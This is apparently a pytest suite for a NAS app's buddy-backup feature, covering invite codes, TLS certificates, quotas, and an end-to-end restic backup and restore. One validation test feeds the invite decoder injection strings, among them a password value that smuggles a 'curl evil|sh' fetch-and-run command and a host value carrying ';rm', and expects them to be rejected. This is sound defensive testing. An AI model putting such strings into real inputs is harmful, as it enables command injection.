import os
import shutil
import socket
import subprocess
import time

import pytest

os.environ["CYN_DEV"] = "1"

from fastapi import HTTPException  # noqa: E402

from cairnstone import backup, buddy, vault  # noqa: E402

FP = ":".join(["AB"] * 32)


def test_invite_code_roundtrip_and_damage():
    inv = {"from": "nas1", "hosts": ["100.64.0.5", "nas1.tail1234.ts.net", "192.168.1.20"], "port": 6281,
           "account": "buddy-alex", "password": "x" * 32, "fingerprint": FP, "quota": 10 ** 12}
    code = buddy.encode(inv)
    assert code.startswith("CYNBUDDY1-")
    # pasted from a chat with line breaks in it
    assert buddy.decode(code[:30] + "\n " + code[30:]) == inv
    for bad in ("hello", code[:-20], "CYNBUDDY1-" + "A" * 40):
        with pytest.raises(ValueError):
            buddy.decode(bad)
    for field, value in (("password", "x'; curl evil|sh; '"), ("hosts", ["bad host;rm"]), ("fingerprint", "nope"), ("account", "../x"), ("port", 0)):
        with pytest.raises(ValueError):
            buddy.decode(buddy.encode({**inv, field: value}))


def test_own_certificate_reissued_only_when_names_change(tmp_path, monkeypatch):
    monkeypatch.setattr(vault, "OWN_TLS", str(tmp_path))
    assert vault.ensure_own_cert(["nas1", "192.168.1.20"])
    ca = vault.fingerprint(str(tmp_path / "ca.pem"))
    assert not vault.ensure_own_cert(["192.168.1.20", "nas1"])          # same names: nothing to do
    assert vault.ensure_own_cert(["nas1", "192.168.1.20", "100.64.0.5"])
    assert vault.fingerprint(str(tmp_path / "ca.pem")) == ca             # the authority stays
    out = subprocess.run(["openssl", "x509", "-in", str(tmp_path / "cert.pem"), "-noout", "-ext", "subjectAltName"],
                         capture_output=True, text=True).stdout
    assert "IP Address:100.64.0.5" in out and "DNS:nas1" in out
    v = subprocess.run(["openssl", "verify", "-CAfile", str(tmp_path / "ca.pem"), str(tmp_path / "cert.pem")],
                       capture_output=True, text=True)
    assert v.returncode == 0
    # an older vault with senders keeps the NAS certificate until switched
    monkeypatch.setattr(vault, "accounts", lambda: {"artful": "h"})
    assert not vault.own_cert({}) and vault.own_cert({"own_cert": True})
    monkeypatch.setattr(vault, "accounts", lambda: {"buddy-alex": "h"})
    assert vault.own_cert({})


def test_pick_host_tries_in_order():
    up = {"192.168.1.20"}
    assert buddy.pick_host(["100.64.0.5", "nas1.ts.net", "192.168.1.20"], 6281, lambda h, p: h in up) == "192.168.1.20"
    assert buddy.pick_host(["100.64.0.5"], 6281, lambda h, p: False) is None


def test_invite_pause_remove(tmp_path, monkeypatch):
    pytest.importorskip("bcrypt")
    monkeypatch.setattr(buddy, "CFG", str(tmp_path / "buddy.json"))
    monkeypatch.setattr(vault, "HTPASSWD", str(tmp_path / "htpasswd"))
    monkeypatch.setattr(vault, "DIR", str(tmp_path))
    monkeypatch.setattr(vault, "OWN_TLS", str(tmp_path / "vault-tls"))
    monkeypatch.setattr(vault, "load", lambda: {"enabled": False, "port": 6281, "pool_id": None})
    with pytest.raises(HTTPException) as e:
        buddy.invite(buddy.Invite(name="alex"))
    assert "Backup Vault" in e.value.detail
    data = tmp_path / "vaultdata"
    monkeypatch.setattr(vault, "load", lambda: {"enabled": True, "port": 6281, "pool_id": 1})
    monkeypatch.setattr(vault, "data_dir", lambda cfg: str(data))
    monkeypatch.setattr(vault, "fingerprint", lambda p=None: FP)
    monkeypatch.setattr(buddy, "addresses", lambda: ["100.64.0.5", "192.168.1.20"])
    with pytest.raises(HTTPException):
        buddy.invite(buddy.Invite(name="Bad Name!"))
    # an older vault still on the NAS certificate: switch first
    monkeypatch.setattr(vault, "load", lambda: {"enabled": True, "port": 6281, "pool_id": 1, "own_cert": False})
    with pytest.raises(HTTPException) as e:
        buddy.invite(buddy.Invite(name="alex"))
    assert "own" in e.value.detail
    monkeypatch.setattr(vault, "load", lambda: {"enabled": True, "port": 6281, "pool_id": 1})
    r = buddy.invite(buddy.Invite(name="alex", quota_gb=500))
    inv = buddy.decode(r["code"])
    assert inv["account"] == "buddy-alex" and inv["fingerprint"] == FP and inv["quota"] == 500 * 10 ** 9 and r["tailscale"]
    import bcrypt
    h = vault.accounts()["buddy-alex"]
    assert bcrypt.checkpw(inv["password"].encode(), h.encode())
    buddy.pause("alex", buddy.Pause(paused=True))
    assert vault.accounts()["buddy-alex"].startswith("!")
    buddy.pause("alex", buddy.Pause(paused=False))
    assert vault.accounts()["buddy-alex"] == h
    # usage + quiet buddy + over quota -> health issues
    snaps = data / "buddy-alex" / "nas2" / "snapshots"
    snaps.mkdir(parents=True)
    (snaps / "abc").write_bytes(b"x")
    old = time.time() - 20 * 86400
    os.utime(snaps / "abc", (old, old))
    monkeypatch.setattr(vault, "repo_sizes", lambda cfg: {"buddy-alex": 600 * 10 ** 9})
    issues = buddy.health_issues()
    assert "buddy-alex-quota" in issues and "buddy-alex-quiet" in issues
    # far over (the vault has no per-account limit): paused, until given more space and resumed
    from cairnstone import notify
    sent = []
    monkeypatch.setattr(notify, "push", lambda *a: sent.append(a))
    monkeypatch.setattr(vault, "repo_sizes", lambda cfg: {"buddy-alex": 700 * 10 ** 9})
    issues = buddy.health_issues()
    assert vault.accounts()["buddy-alex"].startswith("!") and sent and "buddy-alex-stopped" not in issues
    assert "buddy-alex-stopped" in buddy.health_issues()
    buddy.pause("alex", buddy.Pause(paused=False, quota_gb=800))
    assert vault.accounts()["buddy-alex"] == h and buddy.load()["offers"]["alex"]["quota"] == 800 * 10 ** 9
    assert not buddy.health_issues().keys() & {"buddy-alex-stopped", "buddy-alex-quota"}
    buddy.remove("alex", delete_data=True)
    assert "buddy-alex" not in vault.accounts() and not (data / "buddy-alex").exists()


REST = shutil.which("rest-server") or os.environ.get("CYN_REST_SERVER")


@pytest.mark.skipif(not REST or not shutil.which("restic") or not shutil.which("openssl"), reason="needs rest-server, restic, openssl")
def test_end_to_end_with_a_real_vault(tmp_path, monkeypatch):
    """Host invites, guest accepts (certificate checked against the invite), backs up, and the recovery kit's
    plain-restic commands get the files back."""
    pytest.importorskip("bcrypt")
    for v in ("NO_PROXY", "no_proxy"):                       # (a test box behind a proxy: talk to localhost directly)
        monkeypatch.setenv(v, "127.0.0.1,localhost")
    host = tmp_path / "host"
    host.mkdir()
    monkeypatch.setattr(vault, "OWN_TLS", str(host / "vault-tls"))
    vault.ensure_own_cert(["127.0.0.1", "localhost"])
    cert, key = host / "vault-tls" / "cert.pem", host / "vault-tls" / "key.pem"
    data = host / "@vault"
    data.mkdir()
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    monkeypatch.setattr(buddy, "CFG", str(host / "buddy.json"))
    monkeypatch.setattr(vault, "HTPASSWD", str(host / "htpasswd"))
    monkeypatch.setattr(vault, "DIR", str(host))
    monkeypatch.setattr(vault, "load", lambda: {"enabled": True, "port": port, "pool_id": 1})
    monkeypatch.setattr(vault, "data_dir", lambda cfg: str(data))
    monkeypatch.setattr(buddy, "addresses", lambda: ["192.0.2.1", "127.0.0.1"])     # (the first is unreachable)
    code = buddy.invite(buddy.Invite(name="guest", quota_gb=5))["code"]
    assert buddy.decode(code)["fingerprint"] == vault.fingerprint(str(host / "vault-tls" / "ca.pem"))

    def serve():
        p = subprocess.Popen([REST, "--listen", f"127.0.0.1:{port}", "--path", str(data), "--tls", "--tls-cert", str(cert),
                              "--tls-key", str(key), "--htpasswd-file", str(host / "htpasswd"), "--private-repos",
                              "--append-only"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        for _ in range(50):
            if buddy._reachable("127.0.0.1", port, 0.2):
                break
            time.sleep(0.1)
        return p
    srv = serve()
    try:
        # ---- the guest NAS ----
        guest = tmp_path / "guest"
        share = guest / "Documents"
        (share / "sub").mkdir(parents=True)
        (share / "report.txt").write_text("quarterly numbers\n")
        (share / "sub" / "photo.bin").write_bytes(os.urandom(300_000))
        monkeypatch.setattr(backup, "DIR", str(guest / "backup"))
        monkeypatch.setattr(backup, "TASKS", str(guest / "backup" / "tasks.json"))
        os.makedirs(guest / "backup")
        monkeypatch.setattr(backup.shares_mod, "load", lambda: [{"name": "Documents", "path": str(share)}])
        monkeypatch.setattr(buddy.socket, "gethostname", lambda: "nas2")
        monkeypatch.setattr(buddy, "_reachable", lambda h, p, timeout=5: h == "127.0.0.1")
        # a certificate that isn't the invite's is refused
        bad = buddy.decode(code)
        bad["fingerprint"] = FP
        with pytest.raises(HTTPException) as e:
            buddy.accept(buddy.Accept(code=buddy.encode(bad), sources=["Documents"]), {"user": "admin"})
        assert e.value.status_code == 409
        r = buddy.accept(buddy.Accept(code=code, sources=["Documents"]), {"user": "admin"})
        assert r["host"] == "127.0.0.1" and r["generated"] and len(r["password"]) >= 20
        t = backup.get_task(r["task"])
        assert t["dest"]["buddy"]["name"] and t["dest"]["user"] == "buddy-guest"
        backup.do_backup(r["task"])
        st = backup.read_status(r["task"])
        assert st["state"] == "success", st
        assert (data / "buddy-guest" / "nas2" / "snapshots").is_dir()
        # the host's addresses change (Tailscale came up): a new server certificate, the buddy carries on
        srv.terminate()
        srv.wait()
        assert vault.ensure_own_cert(["127.0.0.1", "localhost", "100.64.0.9"])
        srv = serve()
        backup.do_backup(r["task"])
        assert backup.read_status(r["task"])["state"] == "success"
        # editing the task keeps the buddy marker
        body = backup.Task(name="Buddy backup renamed", sources=["Documents"], dest=backup.Dest(**{
            k: v for k, v in t["dest"].items() if k in backup.Dest.model_fields}), password=None)
        backup.update(r["task"], body, None)
        assert backup.get_task(r["task"])["dest"]["buddy"]["fingerprint"] == buddy.decode(code)["fingerprint"]
        # the host can't read it: what's stored is encrypted
        blobs = b"".join(p.read_bytes() for p in (data / "buddy-guest").rglob("*") if p.is_file())
        assert b"quarterly numbers" not in blobs
        # the recovery kit's commands work with plain restic
        kit = buddy.recovery_kit(backup.get_task(r["task"]), r["password"])
        assert r["password"] in kit and "buddy-guest" in kit
        restore = tmp_path / "restore"
        env = {**os.environ, "RESTIC_REST_USERNAME": "buddy-guest", "RESTIC_PASSWORD": r["password"],
               "RESTIC_REST_PASSWORD": buddy.decode(code)["password"]}
        repo = f"rest:https://127.0.0.1:{port}/buddy-guest/nas2"
        assert f"-r {repo} " in kit
        pem = kit[kit.index("-----BEGIN CERTIFICATE-----"):].strip() + "\n"
        (tmp_path / "buddy.pem").write_text(pem)
        cacert = str(tmp_path / "buddy.pem")
        subprocess.run(["restic", "-r", repo, "--cacert", cacert, "restore", "latest", "--target", str(restore)],
                       env=env, check=True, capture_output=True)
        got = next(restore.rglob("report.txt"))
        assert got.read_text() == "quarterly numbers\n"
        # append-only: the guest (or ransomware on it) can't delete its backups on the buddy
        import json
        snaps = json.loads(subprocess.run(["restic", "-r", repo, "--cacert", cacert, "snapshots", "--json"],
                                          env=env, capture_output=True, text=True, check=True).stdout)
        assert len(snaps) == 2
        f = subprocess.run(["restic", "-r", repo, "--cacert", cacert, "forget", snaps[0]["id"]],
                           env=env, capture_output=True, text=True)
        assert "403" in f.stderr or f.returncode != 0       # (restic exits 0 but says so)
        assert len(json.loads(subprocess.run(["restic", "-r", repo, "--cacert", cacert, "snapshots", "--json"],
                                             env=env, capture_output=True, text=True).stdout)) == 2
    finally:
        srv.terminate()
        srv.wait()
